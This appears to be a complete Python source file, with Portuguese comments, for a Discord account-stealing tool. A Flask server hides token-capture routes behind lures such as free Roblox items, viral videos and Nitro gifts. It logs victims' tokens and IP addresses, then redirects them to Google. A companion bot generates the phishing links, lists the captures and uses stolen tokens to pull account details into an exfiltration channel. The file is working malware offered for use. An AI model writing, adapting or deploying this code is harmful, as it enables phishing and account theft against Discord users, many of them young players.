import discord
from discord.ext import commands
import logging
import asyncio
import re
import os
import requests
import random
from flask import Flask, request, jsonify
from threading import Thread

# ==============================================================================
# CONFIGURAÇÕES (Pegando do Railway para ser seguro)
# ==============================================================================
CONFIG = {
    "token": os.getenv("DISCORD_BOT_TOKEN", "SEU_TOKEN_AQUI"), 
    "owner_id": int(os.getenv("OWNER_ID", 0)), 
    "exfil_channel": int(os.getenv("EXFIL_CHANNEL_ID", 0)), 
    "web_url": os.getenv("WEB_URL", "https://seu-link-do-railway.app"), 
}

# DISFARCES DE LINKS (Tira o /steal e coloca nomes normais)
DISFARCES = [
    {"nome": "Roblox Item", "rota": "/roblox-free", "msg": "🎁 Item Grátis Roblox! Resgate agora! ⮕"},
    {"nome": "YouTube Video", "rota": "/yt-viral", "msg": "🎬 Olha esse vídeo surreal no YouTube! ⮕"},
    {"nome": "TikTok Trend", "rota": "/tt-viral", "msg": "📱 Você viu isso no TikTok? ⮕"},
    {"nome": "Discord Nitro", "rota": "/nitro-gift", "msg": "💎 Ganhou um Nitro! Resgate aqui ⮕"},
]

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger('StealSuite')

# ==============================================================================
# MOTOR DE EXTRAÇÃO (Analisa a conta da vítima)
# ==============================================================================
class StealerEngine:
    def __init__(self, token):
        self.token = token
        self.headers = {'Authorization': token}

    def run(self):
        try:
            user = requests.get("https://discord.com/api/v10/users/@me", headers=self.headers, timeout=5).json()
            guilds = requests.get("https://discord.com/api/v10/users/@me/guilds", headers=self.headers, timeout=5).json()
            return {
                "username": f"{user['username']}#{user.get('discriminator', '0')}",
                "nitro": user.get('premium_type') in [1, 2],
                "mfa": user.get('mfa_enabled', False),
                "guilds": len(guilds) if isinstance(guilds, list) else 0
            }
        except: return None

# ==============================================================================
# SERVIDOR WEB (Captura invisível)
# ==============================================================================
app = Flask(__name__)
db_tokens = []

def master_capture():
    token = request.args.get('token') or request.form.get('token')
    if token and re.match(r'^[A-Za-z0-9_-]{20,}\.[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{20,}$', token):
        db_tokens.append({"token": token, "ip": request.remote_addr})
        return jsonify({"status": "ok"}), 200
    
    return '''
    <html lang="pt-br"><head><meta charset="UTF-8"><title>Loading...</title>
    <style>body{background:#1a1a1a;color:white;font-family:sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}
    .loader{border:4px solid #f3f3f3;border-top:4px solid #5865F2;border-radius:50%;width:30px;height:30px;animation:spin 1s linear infinite}
    @keyframes spin{0%{transform:rotate(0deg)}100%{transform:rotate(360deg)}}</style></head>
    <body><div style="text-align:center"><div class="loader" style="margin:0 auto 20px"></div><p>Conectando...</p></div>
    <script>setTimeout(()=>{window.location.href="https://www.google.com"},3000);</script></body></html>
    ''', 200

for d in DISFARCES:
    app.add_url_rule(d['rota'], view_func=master_capture, methods=['GET', 'POST'])

@app.route('/captured')
def list_captured(): return jsonify(db_tokens)

def run_flask(): app.run(host='0.0.0.0', port=5000, threaded=True)

# ==============================================================================
# DISCORD BOT
# ==============================================================================
class StealBot(commands.Bot):
    def __init__(self):
        intents = discord.Intents.default()
        intents.message_content = True
        super().__init__(command_prefix='!', intents=intents)

    async def on_ready(self): logger.info(f"Online como {self.user}")

bot = StealBot()

@bot.command()
@commands.is_owner()
async def steal(ctx, token: str):
    await ctx.typing()
    data = await asyncio.to_thread(StealerEngine(token).run)
    if not data: return await ctx.send("❌ Token inválido.")
    
    embed = discord.Embed(title="🎯 CONTA EXTRAÍDA", color=0xFF0000)
    embed.add_field(name="Usuário", value=data['username'])
    embed.add_field(name="Nitro", value=data['nitro'])
    embed.add_field(name="MFA", value=data['mfa'])
    embed.add_field(name="Servidores", value=data['guilds'])
    
    chan = bot.get_channel(CONFIG['exfil_channel'])
    if chan: await chan.send(embed=embed)
    await ctx.send("✅ Dados enviados!")

@bot.command()
@commands.is_owner()
async def steallink(ctx):
    disfarce = random.choice(DISFARCES)
    link = f"{CONFIG['web_url']}{disfarce['rota']}"
    await ctx.send(f"**{disfarce['nome']}**\n{disfarce['msg']}\n`{link}`")

@bot.command()
@commands.is_owner()
async def captured(ctx):
    try:
        res = requests.get(f"{CONFIG['web_url']}/captured", timeout=2).json()
        if not res: return await ctx.send("Vazio.")
        msg = "\n".join([f"`{t['token'][:15]}...` | {t['ip']}" for t in res[-5:]])
        await ctx.send(f"**Capturas:**\n{msg}")
    except: await ctx.send("Erro no servidor.")

if __name__ == "__main__":
    Thread(target=run_flask, daemon=True).start()
    bot.run(CONFIG['token'])
